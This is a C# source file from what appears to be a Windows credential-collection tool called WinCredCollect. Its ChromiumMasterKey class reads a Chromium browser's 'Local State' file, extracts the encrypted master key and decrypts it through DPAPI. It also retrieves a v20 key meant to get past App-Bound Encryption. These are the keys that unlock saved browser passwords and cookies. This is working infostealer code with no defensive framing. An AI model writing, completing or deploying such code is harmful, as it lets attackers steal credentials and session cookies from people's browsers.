using System;
using System.IO;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;
using WinCredCollect.Core;
using WinCredCollect.Crypto.Abe;

namespace WinCredCollect.Crypto
{
    public sealed class MasterKeys
    {
        public byte[] V10 { get; set; }
        public byte[] V20 { get; set; }
    }

    public static class ChromiumMasterKey
    {
        public static MasterKeys Retrieve(string userDataDir, Browser.BrowserConfig cfg)
        {
            var keys = new MasterKeys();
            var localState = Path.Combine(userDataDir, "Local State");
            if (!File.Exists(localState))
                return keys;

            string content;
            try { content = File.ReadAllText(localState, Encoding.UTF8); }
            catch { return keys; }

            keys.V10 = DecryptV10(content);
            keys.V20 = AbeRetriever.RetrieveV20(content, cfg);
            return keys;
        }

        private static byte[] DecryptV10(string localStateJson)
        {
            var b64 = ExtractJsonString(localStateJson, "encrypted_key");
            if (string.IsNullOrEmpty(b64)) return null;
            try
            {
                var raw = Convert.FromBase64String(b64);
                // strip "DPAPI" prefix (5 bytes)
                if (raw.Length <= 5) return null;
                if (Encoding.ASCII.GetString(raw, 0, 5) != "DPAPI") return null;
                var blob = new byte[raw.Length - 5];
                Buffer.BlockCopy(raw, 5, blob, 0, blob.Length);
                return Dpapi.Unprotect(blob) ?? Dpapi.CryptUnprotect(blob);
            }
            catch (Exception ex)
            {
                Log.Debug("v10 master key: {0}", ex.Message);
                return null;
            }
        }

        internal static string ExtractJsonString(string json, string key)
        {
            var m = Regex.Match(json, "\"" + Regex.Escape(key) + "\"\\s*:\\s*\"([^\"]+)\"");
            return m.Success ? m.Groups[1].Value : null;
        }
    }
}
